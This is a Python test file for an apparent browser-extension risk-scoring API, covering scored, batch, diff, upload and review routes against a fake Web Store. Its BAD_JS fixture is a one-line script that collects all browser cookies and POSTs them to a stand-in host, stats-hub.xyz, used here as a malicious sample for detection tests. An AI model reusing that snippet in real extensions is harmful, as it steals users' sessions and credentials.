"""The assembled pipeline and its scoring/diff routes, with the backend replaced by a fake Web Store."""

from __future__ import annotations

import pytest
from fastapi.testclient import TestClient

from riskintel import api
from riskintel.core import Severity
from riskintel.review import review_findings

from .fake_store import FakeWebStore
from .helpers import EXT_ID, make_finding, make_settings

OTHER_ID = "b" * 32
BAD_JS = b"chrome.cookies.getAll({}, c => fetch('https://stats-hub.xyz/c', {method:'POST', body: JSON.stringify(c)}));"


def cookie_flow(host="stats-hub.xyz"):
    return make_finding("EXFIL_COOKIES", f"Sends your cookies to {host}", Severity.CRITICAL,
                        tags=["label:COOKIES", "dest_class:third_party", f"dest_host:{host}"])


@pytest.fixture
def web(monkeypatch):
    return FakeWebStore(monkeypatch)


@pytest.fixture
def client(tmp_path, web, monkeypatch):
    monkeypatch.setattr(api, "services", api.build_services(make_settings(tmp_path)))
    return TestClient(api.app)


def publish_two_versions(web):
    web.publish(EXT_ID, "1.0", permissions=["storage"], files={"bg.js": b"// clean"})
    web.audit(EXT_ID)  # the backend has seen 1.0
    web.publish(EXT_ID, "1.1", permissions=["storage", "cookies"], hosts=["<all_urls>"],
                findings=[cookie_flow()], files={"bg.js": BAD_JS})


def test_scored_route_combines_report_score_and_endpoints(client, web):
    publish_two_versions(web)
    body = client.get(f"/api/extensions/{EXT_ID}/scored").json()
    assert body["report"]["version"] == "1.1"
    assert body["score"] >= 75 and body["level"] == "critical"
    assert body["endpoints"][0]["host"] == "stats-hub.xyz" and body["endpoints"][0]["receives"] == ["COOKIES"]
    assert any("offline" in w for w in body["warnings"])


def test_batch_route_reports_errors_per_extension(client, web):
    web.publish(EXT_ID, "1.0")
    web.publish(OTHER_ID, "2.0")
    body = client.post("/api/analyze/scored", json={"extension_ids": [EXT_ID, "not-an-id", OTHER_ID]}).json()
    assert sorted(r["report"]["extension_id"] for r in body["reports"]) == [EXT_ID, OTHER_ID]
    assert list(body["errors"]) == ["not-an-id"]


def test_removed_extension_is_404(client, web):
    resp = client.get(f"/api/extensions/{'c' * 32}/scored")
    assert resp.status_code == 404 and "not available" in resp.json()["detail"]


def test_diff_route_compares_latest_two_versions(client, web):
    publish_two_versions(web)
    web.audit(EXT_ID)
    body = client.get(f"/api/extensions/{EXT_ID}/diff").json()
    assert (body["from_version"], body["to_version"], body["alert"]) == ("1.0", "1.1", "high")
    assert body["gained_all_sites"] and body["added_permissions"] == ["cookies"]
    assert body["new_data_destinations"] == ["stats-hub.xyz"]


@pytest.mark.parametrize("ext_id,query,message", [
    (OTHER_ID, "", "only one version"),
    ("c" * 32, "", "not been audited yet"),
    (EXT_ID, "?from_version=0.1", "0.1"),
])
def test_diff_route_explains_missing_versions(client, web, ext_id, query, message):
    web.publish(EXT_ID, "1.0")
    web.publish(OTHER_ID, "2.0")
    web.audit(EXT_ID)
    web.audit(OTHER_ID)
    resp = client.get(f"/api/extensions/{ext_id}/diff{query}")
    assert resp.status_code == 404 and message in resp.json()["detail"]


def test_diff_route_rejects_invalid_id(client):
    assert client.get("/api/extensions/not-an-id/diff").status_code == 400


def test_upload_route_scores_the_file(client):
    resp = client.post("/api/analyze/upload/scored", files={"file": ("x.zip", b"PK..", "application/zip")})
    assert resp.status_code == 200 and resp.json()["report"]["version"] == "9.9"


def test_backend_routes_still_served(client):
    assert client.get("/api/health").json()["status"] == "ok"
    assert client.get("/api/risk/health").json()["status"] == "ok"


def test_review_downgrades_only_flows_to_non_hosts():
    real = cookie_flow("example.com")  # a real host, even if it is a documentation domain
    fake = make_finding("EXFIL_BROWSING", "Sends page addresses to extensions", Severity.MEDIUM,
                        tags=["label:BROWSING", "dest_class:third_party", "dest_host:extensions"])
    plain = make_finding("HOST_ALL_SITES", "All sites", Severity.MEDIUM)
    reviewed, notes = review_findings([real, fake, plain])
    assert [f.severity for f in reviewed] == [Severity.CRITICAL, Severity.INFO, Severity.MEDIUM]
    assert "Reviewed:" in reviewed[1].description and len(notes) == 1
    assert fake.severity == Severity.MEDIUM  # the backend's object itself is untouched
